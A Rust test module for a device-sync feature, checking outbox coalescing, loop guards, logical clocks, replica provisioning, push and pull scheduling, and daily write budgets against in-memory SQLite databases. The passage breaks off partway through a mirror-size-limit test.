//! Tests for device_sync.rs — extracted to keep device_sync.rs focused on production code.
//! Rust resolves this via `#[path]` in device_sync.rs.
#[cfg(test)]
mod tests {
    use super::super::*;
    use rusqlite::Connection;

    fn setup_test_db() -> Connection {
        let conn = Connection::open_in_memory().unwrap();
        crate::db::schema::localdb::provision_local_database(&conn).unwrap();
        provision_sync_bookkeeping(&conn).unwrap();
        // Clear all seeded data (e.g. the default 'Personal' org inserted by
        // provision_local_database) so every test starts with a blank slate.
        // Tests explicitly insert their own rows — seed rows would skew counts
        // and cause UNIQUE constraint failures when tests insert org "a" etc.
        conn.execute_batch(
            "DELETE FROM organizations;
             DELETE FROM workspaces;
             DELETE FROM env_vars;
             DELETE FROM api_tokens;"
        ).unwrap();
        conn
    }

    #[test]
    fn test_ten_edits_one_outbox_row() {
        let conn = setup_test_db();
        let target_id = "test-target-ten-edits";
        let device_id = "test-device-1";

        sync_enable(&conn, target_id, device_id).unwrap();

        // 1. Initial insert into workspaces
        conn.execute(
            "INSERT INTO workspaces (name, path) VALUES ('Workspace Original', '/path/test-ws')",
            [],
        )
        .unwrap();

        let ws_id: i64 = conn
            .query_row("SELECT id FROM workspaces WHERE path = '/path/test-ws'", [], |r| r.get(0))
            .unwrap();

        // 2. Perform 9 consecutive updates on the same workspace row (total 10 operations)
        for i in 1..=9 {
            conn.execute(
                &format!("UPDATE workspaces SET name = 'Workspace Edit {i}' WHERE id = {ws_id}"),
                [],
            )
            .unwrap();
        }

        // 3. Assert exactly ONE unpushed outbox row exists for this row
        let unpushed_count: i64 = conn
            .query_row(
                "SELECT count(*) FROM sync_outbox WHERE target_id = ?1 AND table_name = 'workspaces' AND pushed = 0",
                params![target_id],
                |r| r.get(0),
            )
            .unwrap();

        assert_eq!(
            unpushed_count, 1,
            "Ten edits of one row must coalesce into exactly one unpushed outbox row"
        );

        // 4. Verify that the row holds the latest state and op
        let (op, row_json): (String, String) = conn
            .query_row(
                "SELECT op, row FROM sync_outbox WHERE target_id = ?1 AND table_name = 'workspaces' AND pushed = 0",
                params![target_id],
                |r| Ok((r.get(0)?, r.get(1)?)),
            )
            .unwrap();

        assert_eq!(op, "update");
        assert!(row_json.contains("Workspace Edit 9"));
    }

    #[test]
    fn test_l_table_write_gives_none() {
        let conn = setup_test_db();
        let target_id = "test-target-l-table";
        let device_id = "test-device-1";

        sync_enable(&conn, target_id, device_id).unwrap();

        // Ensure triggers do not exist on L tables
        let trg_count: i64 = conn
            .query_row(
                "SELECT count(*) FROM sqlite_master WHERE type = 'trigger' AND name LIKE '%session_history%'",
                [],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(trg_count, 0, "L tables must never get sync triggers");

        // Insert a workspace row so FK is satisfied
        conn.execute(
            "INSERT INTO workspaces (id, name, path) VALUES (1, 'Test WS', '/path/test-l')",
            [],
        )
        .unwrap();

        // Clear outbox
        conn.execute("DELETE FROM sync_outbox", []).unwrap();

        // Insert into session_history (Mode L)
        conn.execute(
            "INSERT INTO session_history (workspace_id, session_id, cli, channel, started_at) \
             VALUES (1, 'sh-001', 'claude', 'app', datetime('now'))",
            [],
        )
        .unwrap();

        // Insert into chat_messages (Mode L)
        conn.execute(
            "INSERT INTO chat_messages (project_id, session_id, role, content) \
             VALUES ('proj-001', 'sh-001', 'user', 'Hello local only')",
            [],
        )
        .unwrap();

        let l_outbox_count: i64 = conn
            .query_row(
                "SELECT count(*) FROM sync_outbox WHERE table_name IN ('session_history', 'chat_messages', 'userdb')",
                [],
                |r| r.get(0),
            )
            .unwrap();

        assert_eq!(
            l_outbox_count, 0,
            "Writes to Mode L tables must produce zero outbox entries"
        );
    }

    #[test]
    fn test_sync_off_gives_none() {
        let conn = setup_test_db();
        let target_id = "test-target-sync-off";
        let device_id = "test-device-1";

        // Initialize sync but keep it disabled (sync is OFF)
        sync_init(&conn, target_id, device_id).unwrap();

        // Clear outbox
        conn.execute("DELETE FROM sync_outbox", []).unwrap();

        // Insert into workspaces
        conn.execute(
            "INSERT INTO workspaces (name, path) VALUES ('Offline Workspace', '/path/offline-ws')",
            [],
        )
        .unwrap();

        let outbox_count: i64 = conn
            .query_row("SELECT count(*) FROM sync_outbox", [], |r| r.get(0))
            .unwrap();

        assert_eq!(
            outbox_count, 0,
            "When sync is OFF, writes must produce zero outbox entries"
        );
    }

    #[test]
    fn test_disconnect_and_reconnect_sync_row_ids() {
        let conn = setup_test_db();
        let target_id = "test-target-disconnect";
        let device_id = "test-device-1";

        sync_enable(&conn, target_id, device_id).unwrap();

        // Insert a workspace row
        conn.execute(
            "INSERT INTO workspaces (name, path) VALUES ('WS Disconnect Test', '/path/disconnect-ws')",
            [],
        )
        .unwrap();

        let ws_id: i64 = conn
            .query_row("SELECT id FROM workspaces WHERE path = '/path/disconnect-ws'", [], |r| r.get(0))
            .unwrap();

        // Record the assigned sync_id for this local_pk
        let original_sync_id: String = conn
            .query_row(
                "SELECT sync_id FROM sync_row_ids WHERE table_name = 'workspaces' AND local_pk = ?1",
                params![ws_id],
                |r| r.get(0),
            )
            .unwrap();

        let original_device_id: String = conn
            .query_row(
                "SELECT device_id FROM sync_state WHERE target_id = ?1",
                params![target_id],
                |r| r.get(0),
            )
            .unwrap();

        // Perform disconnect
        sync_disconnect(&conn, target_id).unwrap();

        // Assert triggers removed
        let active_trgs: i64 = conn
            .query_row(
                "SELECT count(*) FROM sqlite_master WHERE type = 'trigger' AND name LIKE 'sync_trg_%'",
                [],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(active_trgs, 0, "Disconnect must drop all sync triggers");

        // Assert outbox cleared
        let outbox_count: i64 = conn
            .query_row("SELECT count(*) FROM sync_outbox WHERE target_id = ?1", params![target_id], |r| r.get(0))
            .unwrap();
        assert_eq!(outbox_count, 0, "Disconnect must empty outbox");

        // Assert sync_row_ids and device_id KEPT
        let kept_sync_id: String = conn
            .query_row(
                "SELECT sync_id FROM sync_row_ids WHERE table_name = 'workspaces' AND local_pk = ?1",
                params![ws_id],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(kept_sync_id, original_sync_id);

        let kept_device_id: String = conn
            .query_row(
                "SELECT device_id FROM sync_state WHERE target_id = ?1",
                params![target_id],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(kept_device_id, original_device_id);

        // Reconnect (enable sync again)
        sync_enable(&conn, target_id, device_id).unwrap();

        // Verify reconnect reuses the exact same sync_id
        let reconnected_sync_id: String = conn
            .query_row(
                "SELECT sync_id FROM sync_row_ids WHERE table_name = 'workspaces' AND local_pk = ?1",
                params![ws_id],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(
            reconnected_sync_id, original_sync_id,
            "Reconnect must reuse existing sync_id"
        );
    }

    #[test]
    fn test_delete_gives_tombstone() {
        let conn = setup_test_db();
        let target_id = "test-target-tombstone";
        let device_id = "test-device-1";

        sync_enable(&conn, target_id, device_id).unwrap();

        // Insert row
        conn.execute(
            "INSERT INTO workspaces (name, path) VALUES ('Tombstone WS', '/path/tombstone-ws')",
            [],
        )
        .unwrap();

        let ws_id: i64 = conn
            .query_row("SELECT id FROM workspaces WHERE path = '/path/tombstone-ws'", [], |r| r.get(0))
            .unwrap();

        let sync_id: String = conn
            .query_row(
                "SELECT sync_id FROM sync_row_ids WHERE table_name = 'workspaces' AND local_pk = ?1",
                params![ws_id],
                |r| r.get(0),
            )
            .unwrap();

        // Mark existing outbox row as pushed so next op creates new entry
        conn.execute("UPDATE sync_outbox SET pushed = 1", []).unwrap();

        // Delete the row
        conn.execute("DELETE FROM workspaces WHERE id = ?1", params![ws_id]).unwrap();

        // Assert tombstone in outbox
        let (op, row_json, row_key): (String, String, String) = conn
            .query_row(
                "SELECT op, row, row_key FROM sync_outbox WHERE target_id = ?1 AND table_name = 'workspaces' AND pushed = 0",
                params![target_id],
                |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?)),
            )
            .unwrap();

        assert_eq!(op, "delete", "Delete operation must produce a delete tombstone");
        assert_eq!(row_key, sync_id, "Tombstone row_key must match the row's sync_id");
        assert!(row_json.contains("\"_deleted\":1"));
    }

    #[test]
    fn test_loop_guard_apply_then_push_writes_nothing() {
        let conn = setup_test_db();
        let target_id = "test-target-loop-guard";
        let device_id = "test-device-1";

        sync_enable(&conn, target_id, device_id).unwrap();
        conn.execute("DELETE FROM sync_outbox", []).unwrap();

        // Enter LoopGuard (simulating applying remote changes)
        {
            let _guard = LoopGuard::enter(&conn).unwrap();

            // Insert while loop guard is active
            conn.execute(
                "INSERT INTO workspaces (name, path) VALUES ('Remote WS Applied', '/path/remote-applied')",
                [],
            )
            .unwrap();

            // Update while loop guard is active
            conn.execute(
                "UPDATE workspaces SET name = 'Remote WS Updated' WHERE path = '/path/remote-applied'",
                [],
            )
            .unwrap();

            // Delete while loop guard is active
            conn.execute(
                "DELETE FROM workspaces WHERE path = '/path/remote-applied'",
                [],
            )
            .unwrap();
        }

        // Guard dropped: verify zero outbox records were generated
        let outbox_count: i64 = conn
            .query_row("SELECT count(*) FROM sync_outbox", [], |r| r.get(0))
            .unwrap();

        assert_eq!(
            outbox_count, 0,
            "Writes performed within LoopGuard must never be captured into sync_outbox"
        );
    }

    #[test]
    fn test_hlc_monotonic_clock_rollback() {
        let conn = setup_test_db();
        let target_id = "test-target-hlc-rollback";
        let device_id = "test-device-1";

        sync_init(&conn, target_id, device_id).unwrap();

        // 1. Generate HLC at time T = 1,000,000 ms
        let hlc_1 = next_hlc_with_time(&conn, target_id, 1_000_000).unwrap();
        assert!(hlc_1.starts_with("1000000:0:"));

        // 2. Simulate wall clock rollback to T = 900,000 ms (< 1,000,000)
        let hlc_2 = next_hlc_with_time(&conn, target_id, 900_000).unwrap();
        assert!(
            hlc_2.starts_with("1000000:1:"),
            "Clock rollback must increment counter and preserve highest wall_ms, got: {}",
            hlc_2
        );

        // 3. Another rollback or same ms write
        let hlc_3 = next_hlc_with_time(&conn, target_id, 950_000).unwrap();
        assert!(
            hlc_3.starts_with("1000000:2:"),
            "Subsequent rollback write must keep counter strictly increasing, got: {}",
            hlc_3
        );

        // 4. Physical clock advances past 1,000,000 ms
        let hlc_4 = next_hlc_with_time(&conn, target_id, 1_100_000).unwrap();
        assert!(
            hlc_4.starts_with("1100000:0:"),
            "Clock advancing forward resets counter to 0 and updates wall_ms, got: {}",
            hlc_4
        );
    }

    #[test]
    fn test_hlc_persisted_across_restarts() {
        let temp_dir = tempfile::tempdir().unwrap();
        let db_path = temp_dir.path().join("test_restart.db");
        let target_id = "test-target-hlc-restart";
        let device_id = "test-device-restart";

        let first_hlc = {
            let conn = Connection::open(&db_path).unwrap();
            crate::db::schema::localdb::provision_local_database(&conn).unwrap();
            provision_sync_bookkeeping(&conn).unwrap();
            sync_init(&conn, target_id, device_id).unwrap();

            next_hlc_with_time(&conn, target_id, 2_000_000).unwrap()
        };

        // Reopen database connection to simulate app restart
        let next_hlc = {
            let conn = Connection::open(&db_path).unwrap();
            provision_sync_bookkeeping(&conn).unwrap();

            // Next HLC right after restart during clock lag
            next_hlc_with_time(&conn, target_id, 1_500_000).unwrap()
        };

        assert!(first_hlc.starts_with("2000000:0:"));
        assert!(
            next_hlc.starts_with("2000000:1:"),
            "Restart must preserve persisted HLC wall_ms and continue strictly monotonic sequence"
        );
    }

    #[test]
    fn test_changed_device_id_updates_sync_state_and_keeps_sync_row_ids() {
        let conn = setup_test_db();
        let target_id = "test-target-device-migration";
        let device_id_a = "device-alpha-001";
        let device_id_b = "device-bravo-002"; // Copied to another computer

        // 1. Initialize and enable sync on device A
        let d_a = sync_init(&conn, target_id, device_id_a).unwrap();
        assert_eq!(d_a, device_id_a);
        sync_enable(&conn, target_id, device_id_a).unwrap();

        // 2. Insert workspace row on device A
        conn.execute(
            "INSERT INTO workspaces (name, path) VALUES ('Migration WS', '/path/migration-ws')",
            [],
        )
        .unwrap();

        let ws_id: i64 = conn
            .query_row("SELECT id FROM workspaces WHERE path = '/path/migration-ws'", [], |r| r.get(0))
            .unwrap();

        let original_sync_id: String = conn
            .query_row(
                "SELECT sync_id FROM sync_row_ids WHERE table_name = 'workspaces' AND local_pk = ?1",
                params![ws_id],
                |r| r.get(0),
            )
            .unwrap();

        // 3. Database is copied to device B: sync_init is called with device_id_b
        let d_b = sync_init(&conn, target_id, device_id_b).unwrap();
        assert_eq!(d_b, device_id_b);

        // Assert sync_state updated with device_id_b
        let stored_device: String = conn
            .query_row(
                "SELECT device_id FROM sync_state WHERE target_id = ?1",
                params![target_id],
                |r| r.get(0),
            )
            .unwrap();

        assert_eq!(stored_device, device_id_b);

        // 4. Assert sync_row_ids is completely UNCHANGED
        let sync_id_after_migration: String = conn
            .query_row(
                "SELECT sync_id FROM sync_row_ids WHERE table_name = 'workspaces' AND local_pk = ?1",
                params![ws_id],
                |r| r.get(0),
            )
            .unwrap();

        assert_eq!(
            sync_id_after_migration, original_sync_id,
            "Changed device_id must keep existing sync_row_ids completely unchanged"
        );
    }

    #[test]
    fn test_replica_ddl_generation_and_provisioning() {
        let conn = setup_test_db();
        let replica = Connection::open_in_memory().unwrap();

        provision_replica(&replica, &conn).unwrap();

        // Check replica bookkeeping tables
        let meta_ver: String = replica
            .query_row(
                "SELECT value FROM sync_meta WHERE key = 'schema_version'",
                [],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(meta_ver, crate::device_sync::CURRENT_SCHEMA_VERSION.to_string());

        // Verify all non-L tables exist on replica with exact local table names and sync columns
        for entry in crate::sync_manifest::get_sync_manifest() {
            let tbl = entry.table_name;
            if entry.mode.is_local_only() {
                let exists: bool = replica
                    .query_row(
                        "SELECT count(*) FROM sqlite_master WHERE type = 'table' AND name = ?1",
                        params![tbl],
                        |r| r.get::<_, i64>(0),
                    )
                    .map(|c| c > 0)
                    .unwrap();
                assert!(!exists, "Mode L table {tbl} must NEVER be created on replica");
            } else {
                let exists: bool = replica
                    .query_row(
                        "SELECT count(*) FROM sqlite_master WHERE type = 'table' AND name = ?1",
                        params![tbl],
                        |r| r.get::<_, i64>(0),
                    )
                    .map(|c| c > 0)
                    .unwrap();
                assert!(exists, "Non-L replica table {tbl} must exist on replica");

                // Check sync columns
                let mut col_stmt = replica
                    .prepare(&format!("PRAGMA table_info(\"{tbl}\")"))
                    .unwrap();
                let cols: Vec<String> = col_stmt
                    .query_map([], |r| r.get(1))
                    .unwrap()
                    .flatten()
                    .collect();
                assert!(cols.contains(&"_sid".to_string()));
                assert!(cols.contains(&"_hlc".to_string()));
                assert!(cols.contains(&"_device".to_string()));
                assert!(cols.contains(&"_deleted".to_string()));

                for fk in entry.translated_fk_columns {
                    let fk_sid = format!("{fk}_sid");
                    assert!(
                        cols.contains(&fk_sid),
                        "Replica table {tbl} must contain translated FK sibling column {fk_sid}"
                    );
                }
            }
        }
    }

    #[test]
    fn test_sync_fully_off_without_credentials() {
        let conn = setup_test_db();
        assert!(!is_sync_configured_conn(&conn));

        // Insert empty credentials
        conn.execute(
            "INSERT INTO userdb (user_id, url, token_encrypted) VALUES ('user_1', '', '')",
            [],
        )
        .unwrap();
        assert!(!is_sync_configured_conn(&conn));

        // Insert valid credentials
        conn.execute(
            "UPDATE userdb SET url = 'https://my-turso.turso.io', token_encrypted = 'secret_token_123' WHERE user_id = 'user_1'",
            [],
        )
        .unwrap();
        assert!(is_sync_configured_conn(&conn));
    }

    fn insert_sample_row_helper(conn: &Connection, table_name: &str, sfx: &str) -> Result<(), String> {
        let mut stmt = conn
            .prepare(&format!("PRAGMA table_info(\"{table_name}\")"))
            .map_err(|e| e.to_string())?;

        let mut cols = Vec::new();
        let mut vals = Vec::new();

        let rows = stmt
            .query_map([], |r| {
                let name: String = r.get(1)?;
                let col_type: String = r.get(2)?;
                Ok((name, col_type))
            })
            .map_err(|e| e.to_string())?;

        let is_auto_id = is_autoincrement_id_table(conn, table_name);

        for r in rows.flatten() {
            let (col, col_type) = r;
            if is_auto_id && col == "id" {
                continue;
            }

            let type_upper = col_type.to_uppercase();
            let val = if table_name == "cloud_identity" && col == "id" {
                "1".to_string()
            } else if table_name == "cloud_identity" && col == "payload" {
                format!("'{{\"user\":{{\"id\":\"user_{sfx}\"}}}}'")
            } else if (table_name == "env_vars" && col == "value")
                || ((table_name == "account_cli" || table_name == "org_cli" || table_name == "project_cli") && col == "extra_env")
            {
                format!("'enc:v1:val_{col}_{sfx}'")
            } else if col == "scope" {
                "'project'".to_string()
            } else if col == "chunk" || col == "is_current_machine" || col == "off_platform" {
                "0".to_string()
            } else if col == "channel" {
                "'app'".to_string()
            } else if col == "port" {
                "4665".to_string()
            } else if type_upper.contains("INT") {
                "1".to_string()
            } else if type_upper.contains("REAL") || type_upper.contains("FLOAT") || type_upper.contains("DOUB") {
                "1.5".to_string()
            } else {
                format!("'val_{col}_{sfx}'")
            };

            cols.push(format!("\"{col}\""));
            vals.push(val);
        }

        let sql = format!(
            "INSERT INTO \"{table_name}\" ({}) VALUES ({});",
            cols.join(", "),
            vals.join(", ")
        );

        conn.execute(&sql, [])
            .map_err(|e| format!("Failed to insert sample row for {table_name}: {e}\nSQL: {sql}"))?;

        Ok(())
    }

    #[test]
    fn test_fake_transport_round_trip_all_non_l_tables() {
        let conn_a = setup_test_db();
        let conn_b = setup_test_db();
        let replica_conn = Connection::open_in_memory().unwrap();

        provision_replica(&replica_conn, &conn_a).unwrap();
        let transport = FakeTransport::new(replica_conn);

        let target_id = "roundtrip-target";
        sync_enable(&conn_a, target_id, "machine_a").unwrap();
        sync_enable(&conn_b, target_id, "machine_b").unwrap();

        // 1. Insert sample rows on Device A for all 51 non-L tables
        // Prerequisite parents first
        insert_sample_row_helper(&conn_a, "organizations", "a").unwrap();
        insert_sample_row_helper(&conn_a, "workspaces", "a").unwrap();
        insert_sample_row_helper(&conn_a, "jobs", "a").unwrap();

        let mut non_l_count = 3;
        for entry in crate::sync_manifest::get_sync_manifest() {
            let tbl = entry.table_name;
            if entry.mode.is_local_only()
                || tbl == "organizations"
                || tbl == "workspaces"
                || tbl == "jobs"
                || tbl == "file_bodies" // synced via scan+trigger, not backfill
            {
                continue;
            }
            insert_sample_row_helper(&conn_a, tbl, "a").unwrap();
            non_l_count += 1;
        }
        assert_eq!(non_l_count, 51, "Must cover all 51 non-L tables in manifest (file_bodies excluded from backfill)");

        // 2. Device A pushes to replica
        let pushed = sync_push(&conn_a, target_id, &transport, 500).unwrap();
        assert_eq!(pushed, 51, "All 51 non-L table rows must be pushed (file_bodies via scan+trigger)");

        // Outbox on Device A must now have 0 unpushed rows
        let unpushed_a: i64 = conn_a
            .query_row(
                "SELECT count(*) FROM sync_outbox WHERE pushed = 0",
                [],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(unpushed_a, 0);

        // 3. Device B pulls from replica
        let pulled = sync_pull(&conn_b, target_id, &transport, 500).unwrap();
        assert_eq!(pulled, 51, "All 51 rows must be pulled onto Device B");

        // 4. Assert Device B now contains every single non-L table row
        // (file_bodies excluded — synced via scan+trigger, not backfill)
        for entry in crate::sync_manifest::get_sync_manifest() {
            let tbl = entry.table_name;
            if entry.mode.is_local_only() || tbl == "file_bodies" {
                continue;
            }
            let count_b: i64 = conn_b
                .query_row(
                    &format!("SELECT count(*) FROM \"{tbl}\""),
                    [],
                    |r| r.get(0),
                )
                .unwrap();
            assert!(
                count_b > 0,
                "Device B must contain pulled data for table {tbl}"
            );
        }

        // 5. Critical LoopGuard assertion:
        // Applying remote rows to Device B must NOT trigger local outbox capture!
        let unpushed_b: i64 = conn_b
            .query_row(
                "SELECT count(*) FROM sync_outbox WHERE pushed = 0",
                [],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(
            unpushed_b, 0,
            "Loop guard must ensure Device B outbox has ZERO unpushed rows after pull"
        );

        // 6. Pull then push on Device B writes NOTHING
        let echo_pushed = sync_push(&conn_b, target_id, &transport, 100).unwrap();
        assert_eq!(
            echo_pushed, 0,
            "Pull followed by push on Device B must push ZERO rows"
        );
    }

    #[test]
    fn test_push_debounce_and_continuous_editing_throttle() {
        let conn = setup_test_db();
        let target_id = "test-debounce";
        sync_init(&conn, target_id, "mach-1").unwrap();
        conn.execute(
            "UPDATE sync_state SET enabled = 1, paused = 0 WHERE target_id = ?1",
            params![target_id],
        )
        .unwrap();

        // 1. Initially no outbox rows -> should_push is false
        assert!(!should_push(&conn, target_id, 1_000_000).unwrap());

        // 2. Insert outbox row with created_at = 1_000_000
        conn.execute(
            "INSERT INTO sync_outbox (target_id, table_name, row_key, op, row, hlc, pushed, created_at) \
             VALUES (?1, 'workspaces', 'ws-1', 'insert', '{}', '1000:0:d1', 0, 1000000)",
            params![target_id],
        )
        .unwrap();

        // At t = 1_060_000 (60s later): debounce (120s) not reached
        assert!(!should_push(&conn, target_id, 1_060_000).unwrap());

        // At t = 1_120_000 (120s later): debounce reached
        assert!(should_push(&conn, target_id, 1_120_000).unwrap());

        // 3. Test continuous editing: insert new edit at 1_115_000, resetting debounce timer
        conn.execute(
            "INSERT INTO sync_outbox (target_id, table_name, row_key, op, row, hlc, pushed, created_at) \
             VALUES (?1, 'workspaces', 'ws-2', 'insert', '{}', '1115:0:d1', 0, 1115000)",
            params![target_id],
        )
        .unwrap();

        // At t = 1_150_000: only 35s since last edit (1115000) -> false
        assert!(!should_push(&conn, target_id, 1_150_000).unwrap());

        // User keeps typing up to 1_290_000 (first edit at 1_000_000)
        conn.execute(
            "INSERT INTO sync_outbox (target_id, table_name, row_key, op, row, hlc, pushed, created_at) \
             VALUES (?1, 'workspaces', 'ws-3', 'insert', '{}', '1290:0:d1', 0, 1290000)",
            params![target_id],
        )
        .unwrap();

        // At t = 1_295_000: only 5s since last edit (< 120s) and 295s since first edit (< 300s) -> false
        assert!(!should_push(&conn, target_id, 1_295_000).unwrap());

        // At t = 1_300_000: 300s (5 min) elapsed since first edit -> should_push is true!
        assert!(should_push(&conn, target_id, 1_300_000).unwrap());

        // Force push pushes immediately regardless of debounce
        let replica = Connection::open_in_memory().unwrap();
        provision_replica(&replica, &conn).unwrap();
        let transport = FakeTransport::new(replica);
        let pushed = sync_push_throttled(&conn, target_id, &transport, true, 10).unwrap();
        assert_eq!(pushed, 3);
    }

    #[test]
    fn test_pull_scheduling_intervals_active_and_background() {
        let conn = setup_test_db();
        let target_id = "test-pull-intervals";
        sync_init(&conn, target_id, "mach-1").unwrap();
        conn.execute(
            "UPDATE sync_state SET enabled = 1, paused = 0 WHERE target_id = ?1",
            params![target_id],
        )
        .unwrap();

        // On startup (last_sync_at = 0): should_pull is true
        assert!(should_pull(&conn, target_id, true, 1_000_000).unwrap());
        assert!(should_pull(&conn, target_id, false, 1_000_000).unwrap());

        // Set last_sync_at = 1_000_000
        conn.execute(
            "UPDATE sync_state SET last_sync_at = 1000000 WHERE target_id = ?1",
            params![target_id],
        )
        .unwrap();

        // Active mode: 3 min (180,000 ms)
        assert!(!should_pull(&conn, target_id, true, 1_100_000).unwrap()); // 100s -> false
        assert!(should_pull(&conn, target_id, true, 1_180_000).unwrap()); // 180s -> true

        // Background mode: 15 min (900,000 ms)
        assert!(!should_pull(&conn, target_id, false, 1_500_000).unwrap()); // 500s -> false
        assert!(should_pull(&conn, target_id, false, 1_900_000).unwrap()); // 900s -> true
    }

    #[test]
    fn test_daily_write_budget_pauses_and_raises_inbox_item() {
        let conn = setup_test_db();
        let target_id = "test-budget";
        sync_init(&conn, target_id, "mach-1").unwrap();
        conn.execute(
            "UPDATE sync_state SET enabled = 1, paused = 0 WHERE target_id = ?1",
            params![target_id],
        )
        .unwrap();

        // Insert a workspace so inbox has a foreign key target
        conn.execute(
            "INSERT INTO workspaces (id, name, path) VALUES (1, 'Test Workspace', '/tmp/test')",
            [],
        )
        .unwrap();

        // Set multiplier = 2 for test predictability
        set_sync_write_multiplier(&conn, target_id, 2).unwrap();
        // Set budget = 6 real Turso writes (allows 3 outbox rows * multiplier 2)
        set_daily_write_budget(&conn, target_id, 6).unwrap();

        // Insert 5 outbox rows
        for i in 1..=5 {
            conn.execute(
                "INSERT INTO sync_outbox (target_id, table_name, row_key, op, row, hlc, pushed, created_at) \
                 VALUES (?1, 'workspaces', ?2, 'insert', '{}', '1000:0:d1', 0, 1000000)",
                params![target_id, format!("ws-{i}")],
            )
            .unwrap();
        }

        let replica = Connection::open_in_memory().unwrap();
        provision_replica(&replica, &conn).unwrap();
        let transport = FakeTransport::new(replica);

        // sync_push requested 10 rows, but budget only allows 3 outbox rows (6 / 2)
        let pushed = sync_push(&conn, target_id, &transport, 10).unwrap();
        assert_eq!(pushed, 3, "Push must be clamped to remaining daily budget");

        // Check sync_state
        let (daily_count, paused): (i64, i64) = conn
            .query_row(
                "SELECT daily_write_count, paused FROM sync_state WHERE target_id = ?1",
                params![target_id],
                |r| Ok((r.get(0)?, r.get(1)?)),
            )
            .unwrap();
        assert_eq!(daily_count, 6);
        assert_eq!(
            paused, 1,
            "Sync must be automatically paused when budget reached"
        );

        // Check inbox item created
        let inbox_count: i64 = conn
            .query_row(
                "SELECT count(*) FROM inbox WHERE workspace_id = 1 AND title LIKE 'Daily sync write budget reached%' AND status = 'unread'",
                [],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(inbox_count, 1, "An alert inbox item must be created");

        // Next push while paused pushes 0 rows
        let second_push = sync_push(&conn, target_id, &transport, 10).unwrap();
        assert_eq!(second_push, 0, "No rows pushed while paused");
    }

    #[test]
    fn test_daily_write_budget_reset_after_24h() {
        let conn = setup_test_db();
        let target_id = "test-reset";
        sync_init(&conn, target_id, "mach-1").unwrap();
        conn.execute(
            "UPDATE sync_state SET daily_write_count = 200000, daily_write_budget = 200000, daily_write_reset_at = 1000000 WHERE target_id = ?1",
            params![target_id],
        )
        .unwrap();

        // At t = 999_999 (before reset): count is still 200,000
        let (count, _, reset_at) = check_and_reset_daily_budget(&conn, target_id, 999_999).unwrap();
        assert_eq!(count, 200_000);
        assert_eq!(reset_at, 1_000_000);

        // At t = 1_000_001 (after 24h period): count resets to 0 and reset_at advances 24h
        let (count_reset, _, new_reset) =
            check_and_reset_daily_budget(&conn, target_id, 1_000_001).unwrap();
        assert_eq!(count_reset, 0);
        assert_eq!(new_reset, 1_000_001 + 86_400_000);
    }

    #[test]
    fn test_backfill_in_batches_under_budget() {
        let conn = setup_test_db();
        let target_id = "test-backfill";
        sync_init(&conn, target_id, "mach-1").unwrap();
        conn.execute(
            "UPDATE sync_state SET enabled = 1, paused = 0 WHERE target_id = ?1",
            params![target_id],
        )
        .unwrap();

        // Set multiplier = 2 for test predictability
        set_sync_write_multiplier(&conn, target_id, 2).unwrap();
        // Set budget to 8 real writes (allows 4 outbox rows * multiplier 2)
        set_daily_write_budget(&conn, target_id, 8).unwrap();

        // Insert 10 rows
        for i in 1..=10 {
            conn.execute(
                "INSERT INTO sync_outbox (target_id, table_name, row_key, op, row, hlc, pushed, created_at) \
                 VALUES (?1, 'workspaces', ?2, 'insert', '{}', '1000:0:d1', 0, 1000000)",
                params![target_id, format!("ws-{i}")],
            )
            .unwrap();
        }

        let replica = Connection::open_in_memory().unwrap();
        provision_replica(&replica, &conn).unwrap();
        let transport = FakeTransport::new(replica);

        // Day 1 batch: pushes 4 rows, hits budget, pauses
        let batch_1 = sync_backfill_batch(&conn, target_id, &transport, 4).unwrap();
        assert_eq!(batch_1, 4);

        let limits_1 = get_sync_limits(&conn, target_id).unwrap();
        assert_eq!(limits_1.daily_write_count, 8);
        assert!(limits_1.is_paused);

        // Simulate Day 2: 24h reset & unpause
        conn.execute(
            "UPDATE sync_state SET daily_write_count = 0, paused = 0 WHERE target_id = ?1",
            params![target_id],
        )
        .unwrap();

        // Day 2 batch: pushes next 4 rows
        let batch_2 = sync_backfill_batch(&conn, target_id, &transport, 4).unwrap();
        assert_eq!(batch_2, 4);

        // Simulate Day 3: 24h reset & unpause
        conn.execute(
            "UPDATE sync_state SET daily_write_count = 0, paused = 0 WHERE target_id = ?1",
            params![target_id],
        )
        .unwrap();

        // Day 3 batch: pushes remaining 2 rows
        let batch_3 = sync_backfill_batch(&conn, target_id, &transport, 4).unwrap();
        assert_eq!(batch_3, 2);

        let progress = get_sync_progress(&conn, target_id).unwrap();
        assert_eq!(
            progress.unpushed_count, 0,
            "All 10 rows successfully backfilled across batches"
        );
    }

    #[test]
    fn test_mirror_size_limits_warn_70_and_stop_large_files_at_90() {
        assert_eq!(
            compute_mirror_status(6_999_999, 10_000_000),
            MirrorStatus::Normal
        );
        assert_eq!(
            compute_mirror_status(7_000_000, 10_000_000),
            MirrorStatus::Warning
        );
        assert_eq!(
            compute_mirror_status(8_999_999, 10_000_000),
            MirrorStatus::Warning
        );
        assert_eq!(
            compute_mirror_status(9_000_000, 10_000_000),
            MirrorStatus::Critical
        );

        let conn = setup_test_db();
        let target_id = "test-mirror-capacity";
        sync_init(&conn, target_id, "mach-1").unwrap();
        conn.execute(
            "UPDATE sync_state SET enabled = 1, paused = 0 WHERE target_id = ?1",
            params![target_id],
        )
        .unwrap();

        // Set quota limit = 10 MB (10,000,000 bytes)
        set_mirror_size_limit(&conn, target_id, 10_000_000).unwrap();

        let replica = Connection::open_in_memory().unwrap();
        provision_replica(&replica, &conn).unwrap();
        let transport = FakeTransport::new(replica);

        // Simulate 95% capacity (9.5 MB) -> Critical status
        transport.set_simulated_mirror_size(9_500_000);

        // 1. file_bodies with large body (> 1 MB)
        let large_body = "x".repeat(1_500_000);
        let large_row = serde_json::json!({
            "scope": "project",
            "scope_id": "ws-1",
            "rel_path": "large_file.txt",
            "body": large_body,
        })
        .to_string();
        conn.execute(
            "INSERT INTO sync_outbox (target_id, table_name, row_key, op, row, hlc, pushed, created_at) \
